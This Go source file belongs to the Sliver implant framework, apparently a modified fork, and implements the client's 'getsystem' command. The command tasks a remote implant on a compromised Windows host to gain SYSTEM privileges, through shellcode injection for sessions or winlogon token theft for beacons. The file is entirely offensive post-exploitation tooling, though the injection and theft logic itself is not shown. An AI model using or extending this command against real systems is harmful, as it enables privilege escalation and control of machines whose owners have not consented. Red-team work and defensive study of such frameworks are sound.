package privilege

/*
	Sliver Implant Framework
	Copyright (C) 2021  Bishop Fox

	This program is free software: you can redistribute it and/or modify
	it under the terms of the GNU General Public License as published by
	the Free Software Foundation, either version 3 of the License, or
	(at your option) any later version.

	This program is distributed in the hope that it will be useful,
	but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
	GNU General Public License for more details.

	You should have received a copy of the GNU General Public License
	along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

import (
	"context"

	"google.golang.org/protobuf/proto"

	"github.com/spf13/cobra"

	"github.com/bishopfox/sliver/client/console"
	consts "github.com/bishopfox/sliver/client/constants"
	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
)

// GetSystemCmd - Windows only, attempt to get SYSTEM on the remote system.
// For sessions: spawns a new SYSTEM session via shellcode injection.
// For beacons: performs winlogon token theft in-process (our custom VMGetSystem).
func GetSystemCmd(cmd *cobra.Command, con *console.SliverClient, args []string) {
	session, beacon := con.ActiveTarget.GetInteractive()
	if session == nil && beacon == nil {
		return
	}
	targetOS := getOS(session, beacon)
	if targetOS != "windows" {
		con.PrintErrorf("Command only supported on Windows.\n")
		return
	}

	if beacon != nil {
		getSystemBeaconCmd(cmd, con)
		return
	}

	process, _ := cmd.Flags().GetString("process")
	config := con.GetActiveSessionConfig()
	if config == nil {
		con.PrintErrorf("Failed to derive active session config.\n")
		return
	}

	if config.HTTPC2ConfigName == "" {
		config.HTTPC2ConfigName = consts.DefaultC2Profile
	}

	ctrl := make(chan bool)
	con.SpinUntil("Attempting to create a new sliver session as 'NT AUTHORITY\\SYSTEM'...", ctrl)

	getSystem, err := con.Rpc.GetSystem(context.Background(), &clientpb.GetSystemReq{
		Request:        con.ActiveTarget.Request(cmd),
		Config:         config,
		HostingProcess: process,
	})
	ctrl <- true
	<-ctrl
	if err != nil {
		con.PrintErrorf("%s\n", err)
		return
	}
	PrintGetSystem(getSystem, con)
}

// getSystemBeaconCmd - beacon path: winlogon token theft via VMGetSystem
func getSystemBeaconCmd(cmd *cobra.Command, con *console.SliverClient) {
	ctrl := make(chan bool)
	con.SpinUntil("Tasking beacon: elevate to SYSTEM via winlogon token theft...", ctrl)

	getSystem, err := con.Rpc.VMGetSystem(context.Background(), &sliverpb.InvokeGetSystemReq{
		Request: con.ActiveTarget.Request(cmd),
	})
	ctrl <- true
	<-ctrl
	if err != nil {
		con.PrintErrorf("%s\n", err)
		return
	}

	if getSystem.Response != nil && getSystem.Response.Async {
		con.AddBeaconCallback(getSystem.Response.TaskID, func(task *clientpb.BeaconTask) {
			err = proto.Unmarshal(task.Response, getSystem)
			if err != nil {
				con.PrintErrorf("Failed to decode response %s\n", err)
				return
			}
			PrintGetSystemBeacon(getSystem, con)
		})
		con.PrintAsyncResponse(getSystem.Response)
	} else {
		PrintGetSystemBeacon(getSystem, con)
	}
}

// PrintGetSystem - Print the results of get system (session mode)
func PrintGetSystem(getsystemResp *sliverpb.GetSystem, con *console.SliverClient) {
	if getsystemResp.Response != nil && getsystemResp.Response.GetErr() != "" {
		con.PrintErrorf("%s\n", getsystemResp.GetResponse().GetErr())
		return
	}
	con.Println()
	con.PrintInfof("A new SYSTEM session should pop soon...\n")
}

// PrintGetSystemBeacon - Print the results of beacon-mode getsystem (token theft)
func PrintGetSystemBeacon(getsystemResp *sliverpb.GetSystem, con *console.SliverClient) {
	if getsystemResp.Response != nil && getsystemResp.Response.GetErr() != "" {
		con.PrintErrorf("%s\n", getsystemResp.GetResponse().GetErr())
		return
	}
	con.Println()
	con.PrintInfof("Elevated to SYSTEM via winlogon token theft. Use `whoami` to confirm.\n")
}
